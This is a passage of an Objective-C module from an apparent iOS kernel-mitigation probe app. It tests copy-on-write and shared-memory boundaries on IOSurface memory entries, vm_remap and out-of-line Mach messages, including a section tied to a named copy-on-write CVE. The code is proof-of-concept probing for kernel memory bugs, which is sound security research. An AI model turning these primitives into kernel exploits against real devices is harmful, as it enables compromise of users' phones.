#import "KPKernelMitigationProbeModule.h"
#import "KPLog.h"
#import <UIKit/UIKit.h>
#import <IOSurface/IOSurfaceRef.h>
#import <dlfcn.h>
#import <mach/mach.h>
#import <netinet/in.h>
#import <net/if.h>
#import <arpa/inet.h>
#import <sys/ioctl.h>
#import <sys/mman.h>
#import <sys/mount.h>
#import <sys/resource.h>
#import <sys/socket.h>
#import <sys/stat.h>
#import <sys/sysctl.h>
#import <sys/xattr.h>
#import <fcntl.h>
#import <stdatomic.h>
#import <unistd.h>
#import <uuid/uuid.h>
#import <zlib.h>
#if __has_include(<ptrauth.h>)
#include <ptrauth.h>
#endif

typedef int (*KPCsopsFn)(pid_t pid, unsigned int ops, void *useraddr, size_t usersize);
typedef kern_return_t (*KPMakeMemEntry64Fn)(vm_map_t target_task, memory_object_size_t *size, memory_object_offset_t offset, vm_prot_t permission, mach_port_t *object_handle, mach_port_t parent_handle);
typedef kern_return_t (*KPVmMapFn)(vm_map_t target_task, vm_address_t *address, vm_size_t size, vm_address_t mask, int flags, mach_port_t object, vm_offset_t offset, boolean_t copy, vm_prot_t cur_protection, vm_prot_t max_protection, vm_inherit_t inheritance);

__attribute__((noinline)) static void KPMitigationTextAnchor(void) {}

@interface KPKernelMitigationProbeModule ()
@property (nonatomic, copy) NSString *identifier;
@property (nonatomic, copy) NSString *title;
@property (nonatomic, copy) NSString *subtitle;
@property (nonatomic, copy) NSString *icon;
@property (nonatomic, assign) KPTestSection section;
@end

@implementation KPKernelMitigationProbeModule

- (instancetype)init {
    self = [super init];
    if (self) {
        _identifier = @"v5.kernel.mitigations";
        _title = @"Kernel Boundary & Mitigations";
        _subtitle = @"csops, VM CoW alias, Mach OOL port validation & SPTM/kalloc_type posture";
        _icon = @"cpu";
        _section = KPTestSectionKernelProbes;
    }
    return self;
}

- (NSString *)runReport {
    NSMutableString *report = [NSMutableString string];
    [report appendString:@"=== KexProofV5 · Kernel Boundary & Mitigations (iPhone 15 Pro / 27.0.1) ===\n"];

    uint64_t pagesize = 0, memsize = 0;
    size_t sz = sizeof(uint64_t);
    sysctlbyname("hw.pagesize", &pagesize, &sz, NULL, 0);
    sz = sizeof(uint64_t);
    sysctlbyname("hw.memsize", &memsize, &sz, NULL, 0);
    [report appendFormat:@"hw.pagesize=%llu hw.memsize=%llu uid=%d euid=%d\n",
     pagesize, memsize, getuid(), geteuid()];

    [report appendString:@"\n--- Phase 1: Code Signing Flags (csops) ---\n"];
    KPCsopsFn csopsFn = (KPCsopsFn)dlsym(RTLD_DEFAULT, "csops");
    uint32_t csflags = 0;
    if (csopsFn && csopsFn(getpid(), 0 /* CS_OPS_STATUS */, &csflags, sizeof(csflags)) == 0) {
        [report appendFormat:@"  csflags=0x%08x (valid=%d get_task_allow=%d platform=%d)\n",
         csflags,
         (csflags & 0x00000001) != 0,
         (csflags & 0x00000004) != 0,
         (csflags & 0x04000000) != 0];
    } else {
        [report appendString:@"  csops status unavailable\n"];
    }

    [report appendString:@"\n--- Phase 2: Benign VM Protect, CoW & Shared Remap Check ---\n"];
    vm_address_t addr = 0;
    kern_return_t kr = vm_allocate(mach_task_self(), &addr, 16384, VM_FLAGS_ANYWHERE);
    if (kr == KERN_SUCCESS && addr != 0) {
        memset((void *)addr, 0x5A, 16384);
        kern_return_t pkr = vm_protect(mach_task_self(), addr, 16384, FALSE, VM_PROT_READ);
        vm_address_t alias = 0;
        vm_prot_t curProt = 0, maxProt = 0;
        kern_return_t rkr = vm_remap(mach_task_self(), &alias, 16384, 0, VM_FLAGS_ANYWHERE,
                                     mach_task_self(), addr, TRUE, &curProt, &maxProt, VM_INHERIT_COPY);
        vm_address_t sharedAlias = 0;
        vm_prot_t sCur = 0, sMax = 0;
        kern_return_t skr = vm_remap(mach_task_self(), &sharedAlias, 16384, 0, VM_FLAGS_ANYWHERE,
                                     mach_task_self(), addr, FALSE, &sCur, &sMax, VM_INHERIT_SHARE);
        vm_address_t rAddr = alias;
        vm_size_t rSize = 0;
        vm_region_basic_info_data_64_t rInfo = {0};
        mach_msg_type_number_t rCnt = VM_REGION_BASIC_INFO_COUNT_64;
        mach_port_t objName = MACH_PORT_NULL;
        kern_return_t qkr = vm_region_64(mach_task_self(), &rAddr, &rSize, VM_REGION_BASIC_INFO_64,
                                         (vm_region_info_t)&rInfo, &rCnt, &objName);
        if (objName != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), objName);
        [report appendFormat:@"  vm_allocate=OK prot_ro=0x%x cow_remap=0x%x cur=0x%x max=0x%x\n",
         pkr, rkr, curProt, maxProt];
        [report appendFormat:@"  shared_remap=0x%x cur=0x%x max=0x%x region64=0x%x(shared=%d prot=0x%x/0x%x)\n",
         skr, sCur, sMax, qkr, (int)rInfo.shared, rInfo.protection, rInfo.max_protection];
        if (sharedAlias) vm_deallocate(mach_task_self(), sharedAlias, 16384);
        if (alias) vm_deallocate(mach_task_self(), alias, 16384);
        vm_deallocate(mach_task_self(), addr, 16384);
    } else {
        [report appendFormat:@"  vm_allocate failed: 0x%x\n", kr];
    }

    [KPLog.shared setBreadcrumb:@"kernel:phase2b_cow"];
    [report appendString:@"\n--- Phase 2B: External-Object CoW Boundary (CVE-2026-112576) ---\n"];
    KPMakeMemEntry64Fn makeEntryFn = (KPMakeMemEntry64Fn)dlsym(RTLD_DEFAULT, "mach_make_memory_entry_64");
    KPVmMapFn vmMapFn = (KPVmMapFn)dlsym(RTLD_DEFAULT, "vm_map");
    NSDictionary *sProps = @{
        (__bridge NSString *)kIOSurfaceWidth: @64,
        (__bridge NSString *)kIOSurfaceHeight: @64,
        (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
        (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
    };
    IOSurfaceRef surf = IOSurfaceCreate((__bridge CFDictionaryRef)sProps);
    if (surf && makeEntryFn && vmMapFn) {
        uint32_t lockSeed = 0;
        IOSurfaceLock(surf, 0, &lockSeed);
        void *sBase = IOSurfaceGetBaseAddress(surf);
        size_t sAlloc = IOSurfaceGetAllocSize(surf);
        if (sBase && sAlloc >= 16384) {
            memset(sBase, 0x42, 16384);
        }
        IOSurfaceUnlock(surf, 0, &lockSeed);

        memory_object_size_t entrySz = 16384;
        mach_port_t memEntry = MACH_PORT_NULL;
        kern_return_t mekr = makeEntryFn(mach_task_self(), &entrySz, (memory_object_offset_t)(uintptr_t)sBase,
                                         VM_PROT_READ, &memEntry, MACH_PORT_NULL);
        vm_address_t mappedCow = 0;
        kern_return_t mkr = KERN_FAILURE;
        if (mekr == KERN_SUCCESS && memEntry != MACH_PORT_NULL) {
            mkr = vmMapFn(mach_task_self(), &mappedCow, 16384, 0, VM_FLAGS_ANYWHERE,
                          memEntry, 0, TRUE, VM_PROT_READ, VM_PROT_READ | VM_PROT_WRITE, VM_INHERIT_COPY);
        }

        memory_object_size_t rwSz = 16384;
        mach_port_t rwEntry = MACH_PORT_NULL;
        kern_return_t rwMekr = makeEntryFn(mach_task_self(), &rwSz, (memory_object_offset_t)(uintptr_t)sBase,
                                           VM_PROT_READ | VM_PROT_WRITE, &rwEntry, MACH_PORT_NULL);
        vm_address_t rwMappedCow = 0;
        kern_return_t rwMkr = KERN_FAILURE;
        if (rwMekr == KERN_SUCCESS && rwEntry != MACH_PORT_NULL) {
            rwMkr = vmMapFn(mach_task_self(), &rwMappedCow, 16384, 0, VM_FLAGS_ANYWHERE,
                            rwEntry, 0, TRUE, VM_PROT_READ | VM_PROT_WRITE, VM_PROT_READ | VM_PROT_WRITE, VM_INHERIT_COPY);
        }

        memory_object_size_t cpSz = 16384;
        mach_port_t cpEntry = MACH_PORT_NULL;
        kern_return_t cpMekr = makeEntryFn(mach_task_self(), &cpSz, (memory_object_offset_t)(uintptr_t)sBase,
                                           VM_PROT_READ | 0x200000 /* MAP_MEM_VM_COPY */, &cpEntry, MACH_PORT_NULL);
        vm_address_t cpMappedFalse = 0;
        kern_return_t cpMapKr = KERN_FAILURE;
        if (cpMekr == KERN_SUCCESS && cpEntry != MACH_PORT_NULL) {
            cpMapKr = vmMapFn(mach_task_self(), &cpMappedFalse, 16384, 0, VM_FLAGS_ANYWHERE,
                              cpEntry, 0, FALSE, VM_PROT_READ | VM_PROT_WRITE, VM_PROT_READ | VM_PROT_WRITE, VM_INHERIT_NONE);
        }

        vm_address_t extRemap = 0;
        vm_prot_t eCur = 0, eMax = 0;
        kern_return_t erkr = vm_remap(mach_task_self(), &extRemap, 16384, 0, VM_FLAGS_ANYWHERE,
                                      mach_task_self(), (vm_address_t)(uintptr_t)sBase, TRUE,
                                      &eCur, &eMax, VM_INHERIT_COPY);

        vm_region_extended_info_data_t extInfo = {0};
        mach_msg_type_number_t extCnt = VM_REGION_EXTENDED_INFO_COUNT;
        vm_address_t qAddr = extRemap ?: (vm_address_t)(uintptr_t)sBase;
        vm_size_t qSz = 0;
        mach_port_t qObj = MACH_PORT_NULL;
        kern_return_t qekr = vm_region_64(mach_task_self(), &qAddr, &qSz, VM_REGION_EXTENDED_INFO,
                                          (vm_region_info_t)&extInfo, &extCnt, &qObj);
        if (qObj != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), qObj);

        uint8_t preRemapByte = 0, postRemapByte = 0, postSurfByte = 0;
        vm_region_extended_info_data_t postExtInfo = {0};
        if (erkr == KERN_SUCCESS && extRemap != 0 && (eCur & VM_PROT_WRITE)) {
            preRemapByte = ((volatile uint8_t *)extRemap)[0];
            ((volatile uint8_t *)extRemap)[0] = 0x77;
            postRemapByte = ((volatile uint8_t *)extRemap)[0];
            IOSurfaceLock(surf, kIOSurfaceLockReadOnly, &lockSeed);
            postSurfByte = ((volatile uint8_t *)sBase)[0];
            IOSurfaceUnlock(surf, kIOSurfaceLockReadOnly, &lockSeed);

            vm_address_t pqAddr = extRemap;
            vm_size_t pqSz = 0;
            mach_msg_type_number_t pqCnt = VM_REGION_EXTENDED_INFO_COUNT;
            mach_port_t pqObj = MACH_PORT_NULL;
            vm_region_64(mach_task_self(), &pqAddr, &pqSz, VM_REGION_EXTENDED_INFO,
                         (vm_region_info_t)&postExtInfo, &pqCnt, &pqObj);
            if (pqObj != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), pqObj);
        }

        uint8_t rwPre = 0, rwPost = 0, rwSurfPost = 0;
        vm_region_extended_info_data_t rwExt = {0};
        if (rwMkr == KERN_SUCCESS && rwMappedCow != 0) {
            rwPre = ((volatile uint8_t *)rwMappedCow)[0];
            ((volatile uint8_t *)rwMappedCow)[0] = 0x88;
            rwPost = ((volatile uint8_t *)rwMappedCow)[0];
            IOSurfaceLock(surf, kIOSurfaceLockReadOnly, &lockSeed);
            rwSurfPost = ((volatile uint8_t *)sBase)[0];
            IOSurfaceUnlock(surf, kIOSurfaceLockReadOnly, &lockSeed);
            vm_address_t rqa = rwMappedCow;
            vm_size_t rqs = 0;
            mach_msg_type_number_t rqc = VM_REGION_EXTENDED_INFO_COUNT;
            mach_port_t rqo = MACH_PORT_NULL;
            vm_region_64(mach_task_self(), &rqa, &rqs, VM_REGION_EXTENDED_INFO,
                         (vm_region_info_t)&rwExt, &rqc, &rqo);
            if (rqo != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), rqo);
        }

        uint8_t cpPre = 0, cpPost = 0, cpSurfPost = 0;
        if (cpMapKr == KERN_SUCCESS && cpMappedFalse != 0) {
            cpPre = ((volatile uint8_t *)cpMappedFalse)[0];
            ((volatile uint8_t *)cpMappedFalse)[0] = 0x99;
            cpPost = ((volatile uint8_t *)cpMappedFalse)[0];
            IOSurfaceLock(surf, kIOSurfaceLockReadOnly, &lockSeed);
            cpSurfPost = ((volatile uint8_t *)sBase)[0];
            IOSurfaceUnlock(surf, kIOSurfaceLockReadOnly, &lockSeed);
        }

        memory_object_size_t cpRwSz = 16384;
        mach_port_t cpRwEntry = MACH_PORT_NULL;
        kern_return_t cpRwMekr = makeEntryFn(mach_task_self(), &cpRwSz, (memory_object_offset_t)(uintptr_t)sBase,
                                             VM_PROT_READ | VM_PROT_WRITE | 0x200000 /* MAP_MEM_VM_COPY */, &cpRwEntry, MACH_PORT_NULL);
        vm_address_t cpRwFalse = 0, cpRwTrue = 0;
        kern_return_t cpRwFalseKr = KERN_FAILURE, cpRwTrueKr = KERN_FAILURE;
        uint8_t cpRwTrueSurfPost = 0;
        uint64_t cpRwFalseSm = 0, cpRwFalseRef = 0, cpRwTrueSm = 0, cpRwTrueRef = 0;
        uint8_t cpRwFalseSurfPost = 0, cpRwDeferredSurf = 0, cpRwDeferredRead = 0;
        if (cpRwMekr == KERN_SUCCESS && cpRwEntry != MACH_PORT_NULL) {
            cpRwFalseKr = vmMapFn(mach_task_self(), &cpRwFalse, 16384, 0, VM_FLAGS_ANYWHERE,
                                  cpRwEntry, 0, FALSE, VM_PROT_READ | VM_PROT_WRITE, VM_PROT_READ | VM_PROT_WRITE, VM_INHERIT_NONE);
            cpRwTrueKr = vmMapFn(mach_task_self(), &cpRwTrue, 16384, 0, VM_FLAGS_ANYWHERE,
                                 cpRwEntry, 0, TRUE, VM_PROT_READ | VM_PROT_WRITE, VM_PROT_READ | VM_PROT_WRITE, VM_INHERIT_COPY);
            if (cpRwFalseKr == KERN_SUCCESS && cpRwFalse != 0) {
                ((volatile uint8_t *)cpRwFalse)[4] = 0xBB;
                IOSurfaceLock(surf, kIOSurfaceLockReadOnly, &lockSeed);
                cpRwFalseSurfPost = ((volatile uint8_t *)sBase)[4];
                IOSurfaceUnlock(surf, kIOSurfaceLockReadOnly, &lockSeed);
                vm_address_t qa = cpRwFalse; vm_size_t qs = 0;
                vm_region_extended_info_data_t qi = {0};
                mach_msg_type_number_t qc = VM_REGION_EXTENDED_INFO_COUNT;
                mach_port_t qo = MACH_PORT_NULL;
                if (vm_region_64(mach_task_self(), &qa, &qs, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&qi, &qc, &qo) == KERN_SUCCESS) {
                    cpRwFalseSm = qi.share_mode; cpRwFalseRef = qi.ref_count;
                }
                if (qo != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), qo);
            }
            if (cpRwTrueKr == KERN_SUCCESS && cpRwTrue != 0) {
                ((volatile uint8_t *)cpRwTrue)[2] = 0xAA;
                IOSurfaceLock(surf, kIOSurfaceLockReadOnly, &lockSeed);
                cpRwTrueSurfPost = ((volatile uint8_t *)sBase)[2];
                IOSurfaceUnlock(surf, kIOSurfaceLockReadOnly, &lockSeed);
                vm_address_t qa = cpRwTrue; vm_size_t qs = 0;
                vm_region_extended_info_data_t qi = {0};
                mach_msg_type_number_t qc = VM_REGION_EXTENDED_INFO_COUNT;
                mach_port_t qo = MACH_PORT_NULL;
                if (vm_region_64(mach_task_self(), &qa, &qs, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&qi, &qc, &qo) == KERN_SUCCESS) {
                    cpRwTrueSm = qi.share_mode; cpRwTrueRef = qi.ref_count;
                }
                if (qo != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), qo);
            }
            // Check whether post-entry write to IOSurface propagates to cpRwFalse
            IOSurfaceLock(surf, 0, &lockSeed);
            ((volatile uint8_t *)sBase)[5] = 0xCC;
            IOSurfaceUnlock(surf, 0, &lockSeed);
            cpRwDeferredSurf = 0xCC;
            if (cpRwFalseKr == KERN_SUCCESS && cpRwFalse != 0) {
                cpRwDeferredRead = ((volatile uint8_t *)cpRwFalse)[5];
            }
        }

        // Additional MAP_MEM_VM_COPY (RO copy=0, RW copy=1), MAP_MEM_VM_SHARE (0x400000), and vm_remap(copy=0)
        vm_address_t cpRoAddr = 0, cpCowAddr = 0, shAddr = 0, srRemap = 0, shRemapCow = 0;
        kern_return_t cpRoKr = KERN_FAILURE, cpCowKr = KERN_FAILURE, shMekr = KERN_FAILURE, shMapKr = KERN_FAILURE;
        uint8_t shSurfPost = 0, shCowSurfPost = 0;
        kern_return_t shCowKr = KERN_FAILURE;
        if (cpMekr == KERN_SUCCESS && cpEntry != MACH_PORT_NULL) {
            cpRoKr = vmMapFn(mach_task_self(), &cpRoAddr, 16384, 0, VM_FLAGS_ANYWHERE,
                             cpEntry, 0, FALSE, VM_PROT_READ, VM_PROT_READ, VM_INHERIT_NONE);
            cpCowKr = vmMapFn(mach_task_self(), &cpCowAddr, 16384, 0, VM_FLAGS_ANYWHERE,
                              cpEntry, 0, TRUE, VM_PROT_READ | VM_PROT_WRITE, VM_PROT_READ | VM_PROT_WRITE, VM_INHERIT_COPY);
        }
        memory_object_size_t shSz = 16384;
        mach_port_t shEntry = MACH_PORT_NULL;
        shMekr = makeEntryFn(mach_task_self(), &shSz, (memory_object_offset_t)(uintptr_t)sBase,
                             VM_PROT_READ | VM_PROT_WRITE | 0x400000 /* MAP_MEM_VM_SHARE */, &shEntry, MACH_PORT_NULL);
        if (shMekr == KERN_SUCCESS && shEntry != MACH_PORT_NULL) {
            shMapKr = vmMapFn(mach_task_self(), &shAddr, 16384, 0, VM_FLAGS_ANYWHERE,
                              shEntry, 0, FALSE, VM_PROT_READ | VM_PROT_WRITE, VM_PROT_READ | VM_PROT_WRITE, VM_INHERIT_SHARE);
            if (shMapKr == KERN_SUCCESS && shAddr != 0) {
                ((volatile uint8_t *)shAddr)[2] = 0x66;
                IOSurfaceLock(surf, kIOSurfaceLockReadOnly, &lockSeed);
                shSurfPost = ((volatile uint8_t *)sBase)[2];
                IOSurfaceUnlock(surf, kIOSurfaceLockReadOnly, &lockSeed);
                vm_prot_t scCur = 0, scMax = 0;
                shCowKr = vm_remap(mach_task_self(), &shRemapCow, 16384, 0, VM_FLAGS_ANYWHERE,
                                   mach_task_self(), shAddr, TRUE, &scCur, &scMax, VM_INHERIT_COPY);
                if (shCowKr == KERN_SUCCESS && shRemapCow != 0 && (scCur & VM_PROT_WRITE)) {
                    ((volatile uint8_t *)shRemapCow)[2] = 0x77;
                    IOSurfaceLock(surf, kIOSurfaceLockReadOnly, &lockSeed);
                    shCowSurfPost = ((volatile uint8_t *)sBase)[2];
                    IOSurfaceUnlock(surf, kIOSurfaceLockReadOnly, &lockSeed);
                }
            }
        }
        vm_prot_t srCur = 0, srMax = 0;
        kern_return_t srKr = vm_remap(mach_task_self(), &srRemap, 16384, 0, VM_FLAGS_ANYWHERE,
                                      mach_task_self(), (vm_address_t)(uintptr_t)sBase, FALSE,
                                      &srCur, &srMax, VM_INHERIT_SHARE);
        uint8_t srPostSurf = 0;
        if (srKr == KERN_SUCCESS && srRemap && (srCur & VM_PROT_WRITE)) {
            ((volatile uint8_t *)srRemap)[1] = 0x55;
            IOSurfaceLock(surf, kIOSurfaceLockReadOnly, &lockSeed);
            srPostSurf = ((volatile uint8_t *)sBase)[1];
            IOSurfaceUnlock(surf, kIOSurfaceLockReadOnly, &lockSeed);
        }
        kern_return_t dontneedKr = (extRemap != 0) ? vm_behavior_set(mach_task_self(), extRemap, 16384, VM_BEHAVIOR_DONTNEED) : KERN_INVALID_ADDRESS;
        uint8_t postDontneedByte = (extRemap != 0) ? ((volatile uint8_t *)extRemap)[0] : 0;
        kern_return_t zwpKr = (extRemap != 0) ? vm_behavior_set(mach_task_self(), extRemap, 16384, (vm_behavior_t)7 /* VM_BEHAVIOR_ZERO_WIRED_PAGES */) : KERN_INVALID_ADDRESS;
        uint8_t postZwpByte = (extRemap != 0) ? ((volatile uint8_t *)extRemap)[0] : 0;
        kern_return_t srProtRoKr = (srRemap != 0) ? vm_protect(mach_task_self(), srRemap, 16384, FALSE, VM_PROT_READ) : KERN_INVALID_ADDRESS;
        kern_return_t srProtRwKr = (srRemap != 0) ? vm_protect(mach_task_self(), srRemap, 16384, FALSE, VM_PROT_READ | VM_PROT_WRITE) : KERN_INVALID_ADDRESS;

        // Inspect vm_region_64, vm_purgable_control, mincore, and vm_copy across IOSurface & shared aliases
        void (^describeRegion)(vm_address_t, NSMutableArray<NSString *> *, const char *) = ^(vm_address_t vma, NSMutableArray<NSString *> *outArr, const char *tag) {
            if (!vma) {
                [outArr addObject:[NSString stringWithFormat:@"%s=nil", tag]];
                return;
            }
            vm_address_t qa = vma;
            vm_size_t qs = 0;
            vm_region_extended_info_data_t qi = {0};
            mach_msg_type_number_t qc = VM_REGION_EXTENDED_INFO_COUNT;
            mach_port_t qo = MACH_PORT_NULL;
            kern_return_t qk = vm_region_64(mach_task_self(), &qa, &qs, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&qi, &qc, &qo);
            if (qo != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), qo);
            int pState = -1;
            kern_return_t pk = vm_purgable_control(mach_task_self(), vma, VM_PURGABLE_GET_STATE, &pState);
            char mcVec = -1;
            int mcRc = mincore((const void *)vma, 16384, &mcVec);
            [outArr addObject:[NSString stringWithFormat:@"%s(qk=0x%x,sm=%u,ref=%u,ext=%u,res=%u,purg=0x%x/%d,mc=%d/0x%x)",
                               tag, qk, (unsigned)qi.share_mode, (unsigned)qi.ref_count,
                               (unsigned)qi.external_pager, (unsigned)qi.pages_resident,
                               pk, pState, mcRc, (unsigned)(uint8_t)mcVec]];
        };
        NSMutableArray<NSString *> *regDetails = [NSMutableArray array];
        describeRegion((vm_address_t)(uintptr_t)sBase, regDetails, "sBase");
        describeRegion(shAddr, regDetails, "shAddr");
        describeRegion(srRemap, regDetails, "srRemap");
        describeRegion(cpRoAddr, regDetails, "cpRo");

        vm_address_t vcDst = 0;
        kern_return_t vcAlloc = vm_allocate(mach_task_self(), &vcDst, 16384, VM_FLAGS_ANYWHERE);
        kern_return_t vcKr = (vcAlloc == KERN_SUCCESS && vcDst) ? vm_copy(mach_task_self(), (vm_address_t)(uintptr_t)sBase, 16384, vcDst) : vcAlloc;
        uint8_t vcByte1 = (vcKr == KERN_SUCCESS && vcDst) ? ((volatile uint8_t *)vcDst)[1] : 0;
        if (vcDst) vm_deallocate(mach_task_self(), vcDst, 16384);

        // 2-page (32768B) IOSurface offset=16384 memory entry & vm_map boundary check
        NSDictionary *s2Props = @{
            (__bridge NSString *)kIOSurfaceWidth: @128,
            (__bridge NSString *)kIOSurfaceHeight: @64,
            (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
            (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
        };
        IOSurfaceRef surf2p = IOSurfaceCreate((__bridge CFDictionaryRef)s2Props);
        kern_return_t p2Me0 = KERN_FAILURE, p2Me1 = KERN_FAILURE, p2Map1 = KERN_FAILURE;
        uint8_t p2Page1Surf = 0;
        if (surf2p) {
            uint32_t ls2 = 0;
            IOSurfaceLock(surf2p, 0, &ls2);
            void *b2 = IOSurfaceGetBaseAddress(surf2p);
            size_t a2 = IOSurfaceGetAllocSize(surf2p);
            if (b2 && a2 >= 32768) {
                memset(b2, 0x31, 16384);
                memset((uint8_t *)b2 + 16384, 0x32, 16384);
            }
            IOSurfaceUnlock(surf2p, 0, &ls2);
            if (b2 && a2 >= 32768) {
                memory_object_size_t sz0 = 32768, sz1 = 16384;
                mach_port_t me0 = MACH_PORT_NULL, me1 = MACH_PORT_NULL;
                p2Me0 = makeEntryFn(mach_task_self(), &sz0, (memory_object_offset_t)(uintptr_t)b2,
                                    VM_PROT_READ | VM_PROT_WRITE, &me0, MACH_PORT_NULL);
                p2Me1 = makeEntryFn(mach_task_self(), &sz1, (memory_object_offset_t)((uintptr_t)b2 + 16384),
                                    VM_PROT_READ | VM_PROT_WRITE, &me1, MACH_PORT_NULL);
                vm_address_t p2Addr = 0;
                if (p2Me0 == KERN_SUCCESS && me0 != MACH_PORT_NULL) {
                    p2Map1 = vmMapFn(mach_task_self(), &p2Addr, 16384, 0, VM_FLAGS_ANYWHERE,
                                     me0, 16384, FALSE, VM_PROT_READ | VM_PROT_WRITE, VM_PROT_READ | VM_PROT_WRITE, VM_INHERIT_SHARE);
                    if (p2Map1 == KERN_SUCCESS && p2Addr != 0) {
                        ((volatile uint8_t *)p2Addr)[0] = 0x9A;
                        IOSurfaceLock(surf2p, kIOSurfaceLockReadOnly, &ls2);
                        p2Page1Surf = ((volatile uint8_t *)b2)[16384];
                        IOSurfaceUnlock(surf2p, kIOSurfaceLockReadOnly, &ls2);
                        vm_deallocate(mach_task_self(), p2Addr, 16384);
                    }
                }
                if (me1 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), me1);
                if (me0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), me0);
            }
            CFRelease(surf2p);
        }

        // OOL MACH_MSG_VIRTUAL_COPY & mlock / VM_BEHAVIOR_REUSABLE boundary checks on IOSurface + shared remap
        int mlockSurfRc = mlock(sBase, 16384);
        int mlockSurfErr = (mlockSurfRc == 0) ? 0 : errno;
        vm_region_extended_info_data_t mlInfo = {0};
        if (mlockSurfRc == 0) {
            vm_address_t ma = (vm_address_t)(uintptr_t)sBase;
            vm_size_t ms = 0;
            mach_msg_type_number_t mc = VM_REGION_EXTENDED_INFO_COUNT;
            mach_port_t mo = MACH_PORT_NULL;
            vm_region_64(mach_task_self(), &ma, &ms, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&mlInfo, &mc, &mo);
            if (mo != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), mo);
            munlock(sBase, 16384);
        }
        int mlockSrRc = srRemap ? mlock((void *)srRemap, 16384) : -1;
        int mlockSrErr = (mlockSrRc == 0) ? 0 : errno;
        if (mlockSrRc == 0) munlock((void *)srRemap, 16384);

        kern_return_t reuseKr = srRemap ? vm_behavior_set(mach_task_self(), srRemap, 16384, VM_BEHAVIOR_REUSABLE) : KERN_INVALID_ADDRESS;
        kern_return_t canReuseKr = srRemap ? vm_behavior_set(mach_task_self(), srRemap, 16384, VM_BEHAVIOR_CAN_REUSE) : KERN_INVALID_ADDRESS;
        int msyncRc = srRemap ? msync((void *)srRemap, 16384, MS_INVALIDATE) : -1;
        int msyncErr = (msyncRc == 0) ? 0 : errno;

        // Send sBase via MACH_MSG_OOL_DESCRIPTOR (VIRTUAL_COPY), mutate sBase[6] before rcv, mutate rcv[7] after rcv
        typedef struct {
            mach_msg_header_t hdr;
            mach_msg_body_t body;
            mach_msg_ool_descriptor_t ool;
        } KPOOLMemSendMsg;
        typedef struct {
            mach_msg_header_t hdr;
            mach_msg_body_t body;
            mach_msg_ool_descriptor_t ool;
            mach_msg_trailer_t trailer;
        } KPOOLMemRcvMsg;
        NSString *oolSummary = @"SKIP";
        mach_port_t memPort = MACH_PORT_NULL;
        if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &memPort) == KERN_SUCCESS) {
            mach_port_insert_right(mach_task_self(), memPort, memPort, MACH_MSG_TYPE_MAKE_SEND);
            IOSurfaceLock(surf, 0, &lockSeed);
            ((volatile uint8_t *)sBase)[6] = 0xD0;
            ((volatile uint8_t *)sBase)[7] = 0xD0;
            IOSurfaceUnlock(surf, 0, &lockSeed);

            KPOOLMemSendMsg smsg;
            memset(&smsg, 0, sizeof(smsg));
            smsg.hdr.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0) | MACH_MSGH_BITS_COMPLEX;
            smsg.hdr.msgh_size = sizeof(smsg);
            smsg.hdr.msgh_remote_port = memPort;
            smsg.hdr.msgh_id = 0x5639;
            smsg.body.msgh_descriptor_count = 1;
            smsg.ool.address = sBase;
            smsg.ool.size = 16384;
            smsg.ool.deallocate = FALSE;
            smsg.ool.copy = MACH_MSG_VIRTUAL_COPY;
            smsg.ool.type = MACH_MSG_OOL_DESCRIPTOR;
            kern_return_t sndKr = mach_msg(&smsg.hdr, MACH_SEND_MSG | MACH_SEND_TIMEOUT, sizeof(smsg), 0, MACH_PORT_NULL, 100, MACH_PORT_NULL);

            // Mutate sBase[6] while OOL descriptor sits in port queue
            IOSurfaceLock(surf, 0, &lockSeed);
            ((volatile uint8_t *)sBase)[6] = 0xD1;
            IOSurfaceUnlock(surf, 0, &lockSeed);

            KPOOLMemRcvMsg rmsg;
            memset(&rmsg, 0, sizeof(rmsg));
            kern_return_t rcvKr = (sndKr == KERN_SUCCESS) ?
                mach_msg(&rmsg.hdr, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0, sizeof(rmsg), memPort, 100, MACH_PORT_NULL) : KERN_FAILURE;
            if (rcvKr == KERN_SUCCESS && rmsg.ool.address != NULL && rmsg.ool.size >= 16384) {
                volatile uint8_t *oolPtr = (volatile uint8_t *)rmsg.ool.address;
                uint8_t pre6 = oolPtr[6];
                oolPtr[7] = 0xD2;
                uint8_t post7 = oolPtr[7];
                IOSurfaceLock(surf, kIOSurfaceLockReadOnly, &lockSeed);
                uint8_t surf7 = ((volatile uint8_t *)sBase)[7];
                IOSurfaceUnlock(surf, kIOSurfaceLockReadOnly, &lockSeed);

                vm_address_t oa = (vm_address_t)(uintptr_t)rmsg.ool.address;
                vm_size_t os = 0;
                vm_region_extended_info_data_t oi = {0};
                mach_msg_type_number_t oc = VM_REGION_EXTENDED_INFO_COUNT;
                mach_port_t oo = MACH_PORT_NULL;
                vm_region_64(mach_task_self(), &oa, &os, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&oi, &oc, &oo);
                if (oo != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), oo);

                oolSummary = [NSString stringWithFormat:@"snd=0x%x rcv=0x%x ool6=0x%02x ool7=0x%02x surf7=0x%02x (sm=%u ref=%u ext=%u)",
                              sndKr, rcvKr, pre6, post7, surf7,
                              (unsigned)oi.share_mode, (unsigned)oi.ref_count, (unsigned)oi.external_pager];
                vm_deallocate(mach_task_self(), (vm_address_t)(uintptr_t)rmsg.ool.address, rmsg.ool.size);
            } else {
                oolSummary = [NSString stringWithFormat:@"snd=0x%x rcv=0x%x", sndKr, rcvKr];
            }
